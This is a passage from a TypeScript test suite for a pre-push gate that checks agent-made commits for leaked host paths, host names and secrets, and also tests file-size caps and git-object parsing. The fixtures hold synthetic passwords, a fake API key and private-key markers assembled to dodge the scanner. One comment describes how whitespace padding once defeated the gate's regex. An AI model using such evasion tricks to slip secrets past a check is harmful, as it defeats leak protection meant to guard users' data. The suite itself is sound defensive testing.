      await ok(() => unparsed.checks.find((c) => c.name === "each commit's changes read")?.detail.includes("an entry the gate couldn't parse") === true && capCheck(unparsed)?.pass === false, "a base listing that doesn't parse is a failed read, and the edit is then refused");
    });

    await section("the gate's reading of imports, against Bun's bundler on this checkout's own checks (SMD-5063)", async () => {
      // The gate reads a base's imports with the engine's scan and follows a path as written. The bundler is what
      // resolves a check's imports when CI runs it. Every file the bundler gives for this checkout's checks must be
      // one the gate's reading gives: a check that came to import a file in a form the reading does not follow (a
      // require() call, a name without its ending) fails here, before a run meets a base that holds it.
      const root = realpathSync(join(import.meta.dir, "..", ".."));
      const isFile = (f: string): boolean => { try { return statSync(join(root, f)).isFile(); } catch { return false; } };
      const entries = [...readdirSync(join(root, "scripts")).map((n) => `scripts/${n}`).filter((f) => CI_CHECK_FILE.test(f)), ...CI_CHECK_EXTRA].sort();
      await ok(() => entries.length > CI_CHECK_EXTRA.length && entries.every(isFile), `each extra entry is a file of this checkout, and it holds a check (${entries.filter((e) => !isFile(e)).map((e) => `${e} is no file here: if it was renamed or removed, CI_CHECK_EXTRA in gate.ts names the file a check loads now, or loses the entry`).join("; ") || "all there"})`);
      const read = importClosure(entries, isFile, (f) => { try { return CI_CHECK_RUN_FROM_TEXT.has(f) ? "" : readFileSync(join(root, f), "utf8"); } catch { return null; } });
      // The entry the checker runs as a script is no module to bundle. NODE_ENV and BUN_ENV are pinned as the gate's
      // scan pins them, so the row reads as CI runs a check whatever this process's own are.
      const built = await Bun.build({ entrypoints: entries.filter((e) => isFile(e) && !CI_CHECK_RUN_FROM_TEXT.has(e)).map((e) => join(root, e)), packages: "external", metafile: true, throw: false, ...SCAN_WHERE });
      const bundled = new Set<string>();
      for (const [file, { imports }] of Object.entries(built.metafile?.inputs ?? {})) {
        for (const f of [file, ...imports.filter((i) => !i.external).map((i) => i.path)]) {
          const from = relative(root, resolve(f)).split("\\").join("/");
          if (isFile(from)) bundled.add(from);
        }
      }
      const missed = [...bundled].filter((f) => !read.files.has(f)).sort();
      await ok(() => built.success && bundled.size > entries.length, `the bundler reads this checkout's checks, and gives more files than the entries (${bundled.size} for ${entries.length}; ${built.logs.map((l) => `${l.position?.file ? `${relative(root, l.position.file)}: ` : ""}${l.message}`).join("; ") || "no log"})`);
      await ok(() => read.unread.length === 0 && missed.length === 0, `every file the bundler gives is one the gate's reading gives (${read.files.size} read, ${bundled.size} bundled${missed.length ? `; not read: ${missed.join(", ")}: a check or a file it loads imports each in a form the gate does not follow, so write it as an import of the file's full relative name` : ""}${read.unread.length ? `; ${read.unread.join("; ")}` : ""})`);
    });

    await section("fileCapProblem, the per-file cap's rule (SMD-4967)", async () => {
      const file = (size: number, mode = "100644") => ({ mode, size });
      await ok(() => fileCapProblem("x.ts", FILE_CAP, "100644", undefined) === null && fileCapProblem("x.ts", FILE_CAP + 1, "100644", file(FILE_CAP + 1)) === null, "a file at the cap, or over it at its base size, is within it");
      await ok(() => fileCapProblem("x.ts", 2_000_000 + GROWTH_CAP, "100755", file(2_000_000, "100755")) === null && fileCapProblem("x.ts", 2_000_000 + GROWTH_CAP + 1, "100644", file(2_000_000))?.includes("grown more than") === true, "growth up to the bound passes; a byte past it fails");
      await ok(() => fileCapProblem("x.ts", FILE_CAP + 1, "100644", file(FILE_CAP))?.includes("pushed over") === true && fileCapProblem("x.ts", FILE_CAP + 1, "100644", undefined)?.includes("no regular file over") === true, "pushed over the cap, or new over it, fails");
      await ok(() => fileCapProblem("x.ts", 2_000_000, "100644", file(2_000_000, "120000"))?.includes("no regular file over") === true && fileCapProblem("x.ts", 2_000_000, "120000", file(2_000_000))?.includes("mode 120000: not a regular file") === true && fileCapProblem("x.ts", 2_000_000, "160000", file(2_000_000))?.includes("mode 160000: not a regular file") === true && fileCapProblem("x.ts", 2_000_000, "100664", file(2_000_000))?.includes("mode 100664: not a regular file") === true, "a base entry that isn't a regular file holds no big file to edit; a branch entry that isn't one is named by its mode");
      await ok(() => fileCapProblem("x.ts", 1_500_000, "100644", file(2_000_000)) === null, "a file shrunk, still over the cap, passes");
      await ok(() => fileCapProblem("big\uFFFD.ts", 2_000_000, "100644", file(2_000_000))?.includes("holding U+FFFD") === true && fileCapProblem("big\uFFFD.ts", FILE_CAP, "100644", undefined) === null, "a path that isn't UTF-8 takes no allowance over the cap, whatever the base holds under its decoded name");
      const mapOf = (z: string) => { const t = parseTree(z); return t instanceof Map ? t : null; };
      await ok(() => mapOf("100644 blob abc     12\tx.ts\0")?.get("x.ts")?.size === 12 && parseTree("garbage\0") === "unparsed" && mapOf("160000 commit abc       -\tsub\0")?.get("sub")?.size === 0 && parseTree("100644 blob abc 1\tp\uFFFD\x00100644 blob abd 1\tp\uFFFD\x00") === "twins", "parseTree reads mode, id and size, a gitlink's - as 0, refuses an entry it can't read, and names two paths that read as one");
    });

    await section("the gate's byte-exact readers (SMD-4573)", async () => {
      const id = "a".repeat(40);
      const z = `:000000 120000 ${"0".repeat(40)} ${id} A\0:(glob)z\0:100644 100644 ${id} ${id} M\0dir/f.ts\0`;
      await ok(() => { const r = parseRaw(z); return r.length === 2 && r[0]?.dstMode === "120000" && r[0]?.path === ":(glob)z" && r[1]?.status === "M" && r[1]?.path === "dir/f.ts"; }, "parseRaw reads each entry's modes, ids, status and path as git gives them");
      await ok(() => { const r = parseRaw("not an entry\0x\0"); return r.length === 1 && r[0] === null; }, "an entry that doesn't parse is null, for the caller to fail");
      await ok(() => pathProblem("a/b.ts") === null && pathProblem("l\uFFFDnk") !== null && pathProblem("a\u202Eb") !== null && pathProblem("a\tb") !== null && pathProblem("foo/..") !== null && pathProblem("a//b") !== null && pathProblem("./a") !== null, "pathProblem passes a plain path and names a non-UTF-8 byte, a hidden character, and an empty, . or .. part");
      await ok(() => RENDER_FILE.test(".gitattributes") && RENDER_FILE.test("a/.GitAttributes") && RENDER_FILE.test(".gitmodules") && RENDER_FILE.test(".lfsconfig") && !RENDER_FILE.test("gitattributes.md"), "RENDER_FILE names the files GitHub reads to render, in any directory and any case");
      const fake = (stdout: string, code = 0) => () => ({ code, stdout, stderr: "" });
      const who = "author A <a@x> 1 +0000\ncommitter A <a@x> 1 +0000\n"; // the author and committer lines of each object
      await ok(() => rawMessage(fake(`tree ${id}\n${who}\n[core] x (SMD-9)\n`), "r", "h")?.message === "[core] x (SMD-9)\n", "rawMessage gives the message after the header's end");
      await ok(() => rawMessage(fake(`tree ${id}\n${who}encoding ISO-2022-JP\n\nx\n`), "r", "h")?.problem?.includes("encoding") === true && rawMessage(fake(`tree ${id}\n${who}\ncaf\uFFFD\n`), "r", "h")?.problem?.includes("UTF-8") === true && rawMessage(fake("", 1), "r", "h") === null, "rawMessage names an encoding header and a message that isn't UTF-8, and null for an object it can't read");
      await ok(() => rawMessage(fake(`tree ${id}\n${who}\nencoding in the body is fine\n`), "r", "h")?.problem === null, "an 'encoding' line in the message body, not the header, is no problem");
      await ok(() => rawMessage(fake(`tree ${id}\nparent ${"b".repeat(40)}\nparent hidden text\n${who}\n[core] x (SMD-9)\n`), "r", "h")?.problem?.includes("beyond tree") === true && rawMessage(fake(`tree ${id}\nparent ${"b".repeat(40)}\n${who}\n[core] x (SMD-9)\n`), "r", "h")?.problem === null, "a parent line must hold an id alone, wherever it stands; one that does passes");
      await ok(() => rawMessage(fake(`tree ${id}\n${who}\n[core] x (SMD-9)\n\nbody\n\nmore\n`), "r", "h")?.message.startsWith("[core] x (SMD-9)\n") === true, "the message starts at the header's end, the first blank line, not a later one");
    });

    await section("the gate's host-path check: a host path in a commit's message or added lines fails it, its place recorded, never the path (SMD-5199)", async () => {
      /** A branch of the given commits from base, each a map of files to write (null: remove) and its message. */
      const branchOf = (name: string, commits: { files: Record<string, string | null>; msg: string }[]): void => {
        const w = join(fixture, `work-${name.replace(/\W+/g, "-")}`);
        git(["clone", "-q", bare, w], fixture);
        git(["switch", "-q", "-c", name], w);
        for (const c of commits) {
          for (const [f, t] of Object.entries(c.files)) {
            if (t === null) git(["rm", "-q", f], w);
            else {
              mkdirSync(join(w, f, ".."), { recursive: true });
              writeFileSync(join(w, f), t);
              git(["add", f], w);
            }
          }
          git(["commit", "-q", "-m", c.msg], w);
        }
        git(["push", "-q", "origin", name], w);
      };
      const hostCheck = (r: GateResult) => r.checks.find((c) => c.name === HOST_PATH_CHECK);
      const named = (r: GateResult): string => hostCheck(r)?.detail ?? "";
      await ok(() => { const r = gate(input()); return r.pass && hostCheck(r)?.pass === true; }, "a clean branch passes the host-path check");

      branchOf("agent/smd-9-msgpath", [{ files: { "m.txt": "m\n" }, msg: `[core] the fix, tried at ${FAKE_HOME}/scratch (SMD-9)` }]);
      await ok(() => { const r = gate(input({ branch: "agent/smd-9-msgpath" })); const d = named(r); return !r.pass && hostCheck(r)?.pass === false && /^[0-9a-f]{8}'s message \(~\)$/.test(d) && !d.includes(FAKE_HOME); }, "a commit message holding the home fails, its detail naming the commit's message and ~, not the path");

      branchOf("agent/smd-9-linepath", [{ files: { "notes.md": `run it from ${FAKE_RUN}/clone\nand ${FAKE_TMP}/x\n` }, msg: "[core] notes (SMD-9)" }]);
      await ok(() => { const r = gate(input({ branch: "agent/smd-9-linepath" })); const d = named(r); return !r.pass && /^[0-9a-f]{8}, notes\.md \(<run>, <tmp>\)$/.test(d) && !d.includes(FAKE_HOME) && !d.includes("obr-0123abcd"); }, "an added line holding the run's directory and a temp directory fails, naming the file and <run>, <tmp>: the run's directory not also as ~");

      branchOf("agent/smd-9-addremovepath", [{ files: { "p.txt": `${FAKE_HOME}\n` }, msg: "[core] wip (SMD-9)" }, { files: { "p.txt": null }, msg: "[core] tidy (SMD-9)" }]);
      await ok(() => { const r = gate(input({ branch: "agent/smd-9-addremovepath" })); return !r.pass && /, p\.txt \(~\)$/.test(named(r)); }, "a path added in one commit and removed in the next still fails: the push carries every commit");

      // Only this host's paths: a fixture naming some other run's temp directory, or a home like it, is no leak of this one.
      branchOf("agent/smd-9-otherpath", [{ files: { "fixture.ts": `const tmp = "/private/tmp/obr-deadbeef";\nconst home = "/Users/someone-else";\nconst near = "${FAKE_HOME}x/a";\n` }, msg: "[core] a fixture (SMD-9)" }]);
      await ok(() => { const r = gate(input({ branch: "agent/smd-9-otherpath" })); return passedButRecord(r) && hostCheck(r)?.pass === true; }, "a path that is not this host's own passes, one that only starts like the home among them");

      // A file whose name holds the path, as Claude Code spells a directory after it: the detail shows the name with
      // the path replaced (review passes 1, 3).
      const encodedHome = FAKE_HOME.replace(/[^A-Za-z0-9]/g, "-");
      branchOf("agent/smd-9-namedpath", [{ files: { [`notes/${encodedHome}-x.txt`]: "out\n" }, msg: "[core] a file (SMD-9)" }]);
      await ok(() => { const d = named(gate(input({ branch: "agent/smd-9-namedpath", hostPaths: [...HOST_PATHS, [encodedHome, "~"]] }))); return /, notes\/~-x\.txt \(~\)$/.test(d) && !d.includes("host-fixture-5199"); }, "a file whose name holds the path is named with the path replaced, so the detail holds no path");
      // Review passes 3 and 4: the home's text in a URL's lowercase route, or Claude Code's spelling in another case
      // inside a word, is no path of this host's.
      branchOf("agent/smd-9-inword", [{ files: { "u.ts": `fetch("https://api.example.com${FAKE_HOME.replace("/Users/", "/users/")}/repos");\nconst id = "list${encodedHome.toLowerCase()}alpha";\n` }, msg: "[core] a url (SMD-9)" }]);
      await ok(() => { const r = gate(input({ branch: "agent/smd-9-inword", hostPaths: [...HOST_PATHS, [encodedHome, "~"]] })); return passedButRecord(r) && hostCheck(r)?.pass === true; }, "a URL's lowercase route holding the home's text, or Claude Code's spelling in another case inside a word, passes");

      // Many places: the first HOST_PATH_PLACES named, the rest counted.
      const files: Record<string, string> = {};
      for (let i = 0; i < HOST_PATH_PLACES + 3; i++) files[`f${String(i).padStart(2, "0")}.txt`] = `${FAKE_HOME}\n`;
      branchOf("agent/smd-9-manypaths", [{ files, msg: "[core] many (SMD-9)" }]);
      await ok(() => { const d = named(gate(input({ branch: "agent/smd-9-manypaths" }))); return d.split("; ").length === HOST_PATH_PLACES + 1 && d.endsWith("; and 3 more"); }, `past ${HOST_PATH_PLACES} places, the rest are counted`);

      await ok(() => { const r = gate(input({ branch: "agent/smd-9-msgpath", hostPaths: [] })); return passedButRecord(r); }, "with no host paths given, the check finds none (the live run gives them: live-run.ts hostPathsFor)");
    });

    await section("the gate's host-path check: one of this host's names the base doesn't hold, in a commit's message or added lines, fails it as <host>, never the name (SMD-5270)", async () => {
      const branchOf = (name: string, files: Record<string, string>, msg: string): void => {
        const w = join(fixture, `work-${name.replace(/\W+/g, "-")}`);
        git(["clone", "-q", bare, w], fixture);
        git(["switch", "-q", "-c", name], w);
        for (const [f, t] of Object.entries(files)) {
          mkdirSync(join(w, f, ".."), { recursive: true });
          writeFileSync(join(w, f), t);
          git(["add", f], w);
        }
        git(["commit", "-q", "-m", msg], w);
        git(["push", "-q", "origin", name], w);
      };
      const hostCheck = (r: GateResult) => r.checks.find((c) => c.name === HOST_PATH_CHECK);
      const named = (r: GateResult): string => hostCheck(r)?.detail ?? "";
      const leaks = (d: string): boolean => /example/i.test(d);
      await ok(() => HOST_NAMES.length === 3 && HOST_NAMES[0] === "Example-MacBook-Pro.local", "the fixture's names: the host name, the computer name and the first label once, the longest first");

      // `uname -a` in a commit message: the Verify's case at the gate.
      branchOf("agent/smd-9-msghost", { "m.txt": "m\n" }, "[core] the fix (SMD-9)\n\nuname -a: Darwin Example-MacBook-Pro.local 25.0.0 arm64");
      await ok(() => { const r = gate(input({ branch: "agent/smd-9-msghost" })); const d = named(r); return !r.pass && /^[0-9a-f]{8}'s message \(<host>\)$/.test(d) && !leaks(d); }, "a commit message holding the host name fails, its detail naming the commit's message and <host>, not the name");
      branchOf("agent/smd-9-linehost", { "notes.md": "a prompt: user@Example-MacBook-Pro ~ %\nand Example’s MacBook Pro\n" }, "[core] notes (SMD-9)");
      await ok(() => { const r = gate(input({ branch: "agent/smd-9-linehost" })); const d = named(r); return !r.pass && /^[0-9a-f]{8}, notes\.md \(<host>\)$/.test(d) && !leaks(d); }, "an added line holding the local host name in a prompt, or the computer name, fails, naming the file and <host> once");
      branchOf("agent/smd-9-casehost", { "c.md": "ssh example-macbook-pro.local\nExample's MacBook Pro\n" }, "[core] case (SMD-9)");
      await ok(() => hostCheck(gate(input({ branch: "agent/smd-9-casehost" })))?.pass === false && hostCheck(gate(input({ branch: "agent/smd-9-casehost", hostNames: ["Example-MacBook-Pro.local"] })))?.pass === false && hostCheck(gate(input({ branch: "agent/smd-9-casehost", hostNames: ["Example’s MacBook Pro"] })))?.pass === false, "a name in another case, and the computer name with a straight apostrophe, fail too");
      branchOf("agent/smd-9-filehost", { "logs/Example-MacBook-Pro.txt": "out\n" }, "[core] a log (SMD-9)");
      await ok(() => { const d = named(gate(input({ branch: "agent/smd-9-filehost" }))); return /, logs\/<host>\.txt \(<host>\)$/.test(d) && !leaks(d); }, "a file whose name holds the host name is named with it replaced, so the detail holds no name");
      branchOf("agent/smd-9-inwordhost", { "w.md": "Example-MacBook-Pros and xExample-MacBook-Pro\n" }, "[core] words (SMD-9)");
      await ok(() => { const r = gate(input({ branch: "agent/smd-9-inwordhost" })); return passedButRecord(r) && hostCheck(r)?.pass === true; }, "a longer word holding the name passes: it is another word");

      // A name the base holds is public already: not looked for (the README holds `base`); one it doesn't is.
      branchOf("agent/smd-9-basehost", { "b.md": "the base copy\n" }, "[core] base words (SMD-9)");
      await ok(() => passedButRecord(gate(input({ branch: "agent/smd-9-basehost", hostNames: ["base"] }))) && hostCheck(gate(input({ branch: "agent/smd-9-basehost", hostNames: ["copy"] })))?.pass === false, "a name the base holds is not looked for; one it doesn't hold is");
      await ok(() => { const i = input({ hostNames: ["Base", "copy", "Example-MacBook-Pro"] }); return JSON.stringify(hostNamesToFind(i)) === JSON.stringify(["copy", "Example-MacBook-Pro"]); }, "hostNamesToFind: the base is searched in any case");
      // Review pass 2: the computer name a file wraps across two lines, and a name after a JSON escape's \n in a fixture.
      branchOf("agent/smd-9-wraphost", { "w.md": "this ran on Example’s\nMacBook Pro today\n" }, "[core] a wrapped name (SMD-9)");
      await ok(() => { const r = gate(input({ branch: "agent/smd-9-wraphost" })); const d = named(r); return !r.pass && /^[0-9a-f]{8}, w\.md \(<host>\)$/.test(d) && !leaks(d); }, "the computer name wrapped across two added lines fails, naming the file and <host>");
      branchOf("agent/smd-9-jsonhost", { "t.json": `{"out":"Last login\\nExample-MacBook-Pro:~ me$ ls"}\n` }, "[core] a transcript (SMD-9)");
      await ok(() => { const r = gate(input({ branch: "agent/smd-9-jsonhost" })); return !r.pass && /, t\.json \(<host>\)$/.test(named(r)); }, "a name after a JSON escape's \\n in an added line fails");
      // Review pass 3: a recorded session whose prompt is coloured (a terminal colour code ends in a letter).
      const esc = String.fromCharCode(27);
      branchOf("agent/smd-9-colourhost", { "s.cast": `[0.1, "o", "${esc}[01;32mExample-MacBook-Pro${esc}[0m:~ me$ ls"]\n` }, "[core] a recording (SMD-9)");
      await ok(() => { const r = gate(input({ branch: "agent/smd-9-colourhost" })); return hostCheck(r)?.pass === false && /, s\.cast \(<host>\)$/.test(named(r)); }, "a coloured prompt holding the host name in an added line fails the host-path check");
      branchOf("agent/smd-9-colouronly", { "c.cast": `[0.1, "o", "${esc}[1mExample-MacBook-Pros"]\n` }, "[core] a longer word (SMD-9)");
      await ok(() => hostCheck(gate(input({ branch: "agent/smd-9-colouronly" })))?.pass === true, "after a colour code, a longer word holding the name still passes");
      // Review pass 4: a file padding a long run of white space after the computer name's first word met the regex
      // engine's backtracking limit, so no name in the commit was found and the gate passed. The name is in a file git
      // lists after the padding, so the commit's lines read whole meet the run first.
      // 950,000 line ends, the file under the gate's 1,000,000-byte cap: the commit's lines read whole meet the limit
      // from about 700,000 (Bun 1.4), so there is room for an engine with a higher one (review pass 6).
      branchOf("agent/smd-9-padhost", { "pad.txt": `Example’s${"\n".repeat(950_000)}`, "z-notes.md": "uname: Example-MacBook-Pro\n" }, "[core] padding (SMD-9)");
      await ok(() => { const r = gate(input({ branch: "agent/smd-9-padhost" })); return hostCheck(r)?.pass === false && /, z-notes\.md \(<host>\)/.test(named(r)); }, "a long run of white space after the computer name's first word hides no host name from the gate");
      // Review pass 1: a name the base holds only inside longer words (`bas` in `base`) is not public: looked for.
      branchOf("agent/smd-9-wordhost", { "n.md": "uname -n: bas\n" }, "[core] a word (SMD-9)");
      await ok(() => hostCheck(gate(input({ branch: "agent/smd-9-wordhost", hostNames: ["bas"] })))?.pass === false && JSON.stringify(hostNamesToFind(input({ hostNames: ["bas", "Base"] }))) === JSON.stringify(["bas"]), "a name the base holds only inside a longer word is looked for: the base is searched for whole words, as commits are");
      const noGrep = deps({ git: (args) => (args.includes("grep") ? { code: 128, stdout: "", stderr: "fatal: x" } : git(args, fixture)) });
      await ok(() => hostCheck(gate(input({ branch: "agent/smd-9-basehost", hostNames: ["base"], deps: noGrep })))?.pass === false, "a name the base's search couldn't answer for is looked for");
      await ok(() => passedButRecord(gate(input({ branch: "agent/smd-9-msghost", hostNames: [] }))), "with no host names given, the check finds none (the live run gives them: live-run.ts hostNamesOf)");
    });

    await section("the gate's secret check lets by what the base already holds, and a password's type or name (SMD-5314)", async () => {
      // The scanner the gate is wired to (live-run.ts), over real commits. The lines are made from parts, so that this
      // file holds none the scan flags but what `main` held before it.
      const real = deps({ scanSecrets: (t) => (scanForSecrets(t) as { reason: string }[]).map((f) => f.reason) });
      const word = ["pass", "word"].join(""), pg = ["post", "gres"].join(""), fresh = ["Kp7m", "Wq2zR9x"].join("");
      const ref = (name: string): string => ["$", "{", name, "}"].join("");
      const WORD = word.toUpperCase(), PG = `PG${WORD}`;
      const letters = String.fromCharCode(...Array.from({ length: 26 }, (_, i) => 65 + i), ...Array.from({ length: 26 }, (_, i) => 97 + i));
      const alphabet = `${letters}0123456789+/`, other = [...alphabet].reverse().join("");
      const w = join(fixture, "work-held");
      git(["clone", "-q", bare, w], fixture);
      git(["switch", "-q", "-c", "held-base"], w);
      writeFileSync(join(w, "fixture.ts"), [`const url = "${pg}://${pg}:${pg}@localhost:5432/x";`, `const base = "http://user:${ref("PLANTED")}@127.0.0.1";`, `// ${PG}=${pg} psql`, `const abc = "${alphabet}";`, `const longer = "${pg}://app:${fresh}more@h";`, ""].join("\n"));
      git(["add", "fixture.ts"], w);
      git(["commit", "-q", "-m", "[core] fixtures (SMD-1)"], w);
      git(["push", "-q", "origin", "held-base"], w);
      const heldBase = git(["rev-parse", "HEAD"], w).stdout.trim();
      let n = 0;
      const secret = (line: string, over: Partial<GateInput> = {}, message = "[core] a line (SMD-9)") => {
        const branch = `agent/smd-9-held-${++n}`;
        git(["switch", "-q", "-c", branch, heldBase], w);
        writeFileSync(join(w, "added.ts"), `${line}\n`);
        git(["add", "added.ts"], w);
        git(["commit", "-q", "-m", message], w);
        git(["push", "-q", "origin", branch], w);
        return gate(input({ base: heldBase, branch, deps: real, ...over })).checks.find((c) => c.name === "no secret in the commits, messages or report");
      };
      // Each line reads as a secret to the scan, or its row says nothing.
      const flagged = (line: string): boolean => (scanForSecrets(line) as unknown[]).length > 0;
      const wrong = (lines: string[], pass: boolean): string => lines.filter((l) => !flagged(l) || secret(l)?.pass !== pass).join(" | ");
      const held = [`  const at = "${pg}://${pg}:${pg}@127.0.0.1/y";`, `  const provider = "http://user:${ref("PLANTED")}@127.0.0.1:1/v1";`, `${PG}=${pg} psql -h localhost`, `const again = "${alphabet}";`];
      const heldWrong = wrong(held, true);
      await ok(() => heldWrong === "", `an added line holding a string the base holds passes: its default database URL, its planted URL, its password assignment, its base64 alphabet${heldWrong && `: not ${heldWrong}`}`);
      const news = [`const at = "${pg}://${pg}:${fresh}@localhost/x";`, `${PG}=${fresh} psql`, `const another = "${other}";`, `MY_${PG}=${pg}`, `const at = "${pg}://app:${fresh}@h";`];
      const newsWrong = wrong(news, false);
      await ok(() => newsWrong === "", `one the base doesn't hold fails: a new password in the same URL, in the same assignment, another token of the same kind, the base's value under another name, and the start of a longer string of the base's${newsWrong && `: not ${newsWrong}`}`);
      await ok(() => secret(["-----BEGIN PRIVATE", "KEY-----\n"].join(" ") + alphabet + ["\n-----END PRIVATE", "KEY-----"].join(" "))?.pass === false, "a finding of more than one line is never held, though the base holds one of its lines");
      const names = [`  ${word}: string;`, `  ${word}: string | null;`, `  ${word}: input.${word},`, `  { user, ${word}: opts.${word}, host: "localhost" }`, `      ${PG}: ${ref(`DB_${WORD}`)}`, `${PG}="$${PG}" psql`, `redis://app:${ref(`REDIS_${WORD}`)}@cache`];
      const namesWrong = wrong(names, true);
      await ok(() => namesWrong === "", `a new line that gives a password a type or another name passes${namesWrong && `: not ${namesWrong}`}`);
      const values = [`  ${word}: ${fresh},`, `  ${word}: hunterhunter,`, `  ${word}: "string",`, `${word}=$${"ecretWord1"}`, `      ${PG}: ${ref(`${PG}:-${fresh}`)}`, `  ${word}: string = "${fresh}"`, `  ${word}: process.env.DB_${WORD} ?? "${fresh}"`, `  ${word}: live ? env.DB_${WORD} : "${fresh}"`, `  ${word}: env.DB_${WORD} ??\n    "${fresh}"`, `const ${word} = env.PRE_${WORD} + "${fresh}";`];
      const valuesWrong = wrong(values, false);
      await ok(() => valuesWrong === "", `one that gives it a value fails: a bare word, a type's name in quotes, a shell's $ on a password, and a default, a fallback, a ternary, the next line's or a joined text after a name or a type${valuesWrong && `: not ${valuesWrong}`}`);
      await ok(() => secret(`${names[0]}\n${values[0]}`)?.pass === false && secret(`${held[2]}\n${news[1]}`)?.pass === false, "and a line let by hides no other of the same rule beside it");
      const clean = "const fine = 1;";
      // SMD-5796: a call given to a password's name, and a key the base holds given a credential's. The base holds the
      // strings the calls below quote, and the key whole (the lines' own base, so the rows above keep theirs).
      const key = ["sk", "live", `${fresh}${fresh}PlantedKey0123456789`].join("-"), camel = `with${word[0].toUpperCase()}${word.slice(1)}`;
      git(["switch", "-q", "-c", "call-base", heldBase], w);
      writeFileSync(join(w, "calls.ts"), [`const ${camel} = Bun.spawn(["bun", "index.ts"], { env: { URL: "http://svc:planted9@api", KEY: "x".repeat(64) }, stdout: "pipe" });`, `for (const planted of ["${key}"]) use(planted);`, "const at = `http://127.0.0.1:${port}/v1`, pin = 12345678;", ""].join("\n"));
      git(["add", "calls.ts"], w);
      git(["commit", "-q", "-m", "[core] calls (SMD-1)"], w);
      git(["push", "-q", "origin", "call-base"], w);
      const callBase = git(["rev-parse", "HEAD"], w).stdout.trim();
      const onCalls = (line: string, over: Partial<GateInput> = {}) => {
        const branch = `agent/smd-9-call-${++n}`;
        git(["switch", "-q", "-c", branch, callBase], w);
        writeFileSync(join(w, "added.ts"), `${line}\n`);
        git(["add", "added.ts"], w);
        git(["commit", "-q", "-m", "[core] a line (SMD-9)"], w);
        git(["push", "-q", "origin", branch], w);
        return gate(input({ base: callBase, branch, deps: real, ...over })).checks.find((c) => c.name === "no secret in the commits, messages or report");
      };
      const wrongCalls = (lines: string[], pass: boolean): string => lines.filter((l) => !flagged(l) || onCalls(l)?.pass !== pass).join(" | ");
      const calls = [`const ${camel} = atCut.child(Bun.spawn(["bun", "index.ts"], { env: { URL: "http://svc:planted9@api", KEY: "x".repeat(64) }, stdout: "pipe" }));`, `  ${word}: this.#held.read(name),`, `  { ${word}: a?.b!.c(k), at: 1 }`, `const ${word} = held.at(\`http://127.0.0.1:\${port}/v1\`, "", 12345678);`, `const ${word} = held.at(\`http://127.0.0.1:\${f({ a: "pipe" })}/v1\`);`];
      const callsWrong = wrongCalls(calls, true);
      await ok(() => callsWrong === "", `a password's name given a call by a dotted name passes where the base holds every string and long number on the line: SMD-5490's line, a private method's, an optional one's, a template's pieces and what its \${…} quotes${callsWrong && `: not ${callsWrong}`}`);
      const gives = [`const ${word} = decrypt("${fresh}");`, `  ${word}: hunterhunter(k),`, `const ${word} = vault.read(k) && "pipe";`, `const ${word} = vault.read(k) &&\n  "${fresh}";`, `const ${word} = vault.decrypt("${fresh}");`, `const ${word} = vault.decrypt("${fresh.slice(0, 5)}" + "${fresh.slice(5)}");`, `const ${word} = vault.read("bun") + "${fresh}";`, `const ${word} = vault.read(k) ?? "${fresh}";`, `const ${word} = vault.read(k) ??\n  "${fresh}";`, `const ${word} = vault.read(k,\n  "${fresh}");`, `const ${word} = vault.read(\`\${f("${fresh}")}\`);`, `const ${word} = vault.read(\`pipe\${k}${fresh}\`);`, `const ${word} = vault.read(87654321);`, `const ${word} = vault.read(k); // it's ${fresh}`, `(${word} = vault.read(k)) || "${fresh}";`, `const ${word} = vault.read(k) ?? "pipe";`, `const ${word} = vault.read(k).trim() + "pipe";`, `const ${word} = "vault.read(k)";`, `const ${word} = "vault.read(k)"; // "`, `const ${word} = vault.read(k);${" ".repeat(5000)}`];
      const givesWrong = wrongCalls(gives, false);
      await ok(() => givesWrong === "", `and fails where the line gives a value the base lacks: a call by a bare name, a new string in the call, over a joined text, joined to it, as its fallback, on the next line, inside a template or its \${…}, a new number, one after a quote left open, one past the bracket that holds the call, a string the base holds joined to it or in its place, a call in quotes, and a line past 5,000 characters${givesWrong && `: not ${givesWrong}`}`);
      await ok(() => onCalls(`const SECRET = "${key}";`)?.pass === true && onCalls(`const SECRET = "${key}" + more;\nconst SECRET2 = "${key.replace("Planted", "Another")}";`)?.pass === false && onCalls(`const SECRET = "${key}";`, { base: heldBase })?.pass === false, "a key the base holds whole passes under a credential's name new to it (SMD-3261's line); another key doesn't, nor the same one on a base without it");
      await ok(() => onCalls(`const SECRET = "${key.replace("Planted", "Another")}";`)?.detail.includes("added: credential assignment") === true, "and a new key is named by both rules, the credential's with its shape's");
      await ok(() => onCalls(clean, { workerReport: `The line is \`const ${camel} = atCut.child(Bun.spawn(["bun", "index.ts"]))\`, and the server's own.` })?.pass === true && onCalls(clean, { workerReport: `Ran \`const ${word} = vault.decrypt("${fresh}")\`.` })?.pass === false, "the report's inline code is read to its closing backtick, prose after it aside: a held call passes, one with a new string fails");
      await ok(() => quotedIn('a.b("x\\"y", [`p${q("r")}s`], 1234567)')?.strings.join("|") === 'x\\"y|p|r|s|1234567' && quotedIn("a.b((c)).d(e)")?.after === 8 && quotedIn("a.b(c") === null && quotedIn('a.b("c)') === null && quotedIn("a.b(`c${d)") === null, "quotedIn: an escaped quote, a template's pieces and what it quotes, a long number; null where a bracket or a quote is left open");
      await ok(() => secret(clean, { workerReport: `Ran ${held[2]}.\nThe type is ${names[0].trim()}` })?.pass === true && secret(clean, { workerReport: `Ran ${news[1]}.` })?.detail === "report: password assignment", "the report is read alike: the base's assignment and a type pass, a new password fails");
      await ok(() => secret(clean, { workerReport: `${word[0].toUpperCase()}${word.slice(1)}: verified by the suite.` })?.pass === false, "and the word with a colon and prose after it still fails: a bare word may be the password");
      await ok(() => secret(clean, {}, `[core] a line (SMD-9)\n\nRan with ${held[2]}.`)?.detail === "message: password assignment", "a commit's message has no such allowance");
      const noGrep: GateDeps = { ...real, git: (args, opts) => (args.includes("grep") ? { code: 128, stdout: "", stderr: "fatal: x" } : git(args, fixture, opts)) };
      await ok(() => secret(held[2], { deps: noGrep })?.pass === false && secret(names[0], { deps: noGrep })?.pass === true, "a string the base's search couldn't answer for stays a finding; a type needs no search");
      await ok(() => secretsNew("no such rule here", () => ["a rule of its own"], () => true).join() === "a rule of its own", "a rule the hook's scan doesn't name in the text keeps its finding");
      const look = heldByBase(input({ deps: deps({ git: () => ({ code: 0, stdout: "", stderr: "" }) }) }));
      await ok(() => Array.from({ length: 205 }, (_, i) => `v${i}`).filter(look).length === 200 && look("v0") && !look("a\nb"), "at most 200 strings are looked for in the base, each once; past that, and with a line break, a string is not held");
    });

    await section("the gate's secret, size, work and CI-file checks", async () => {
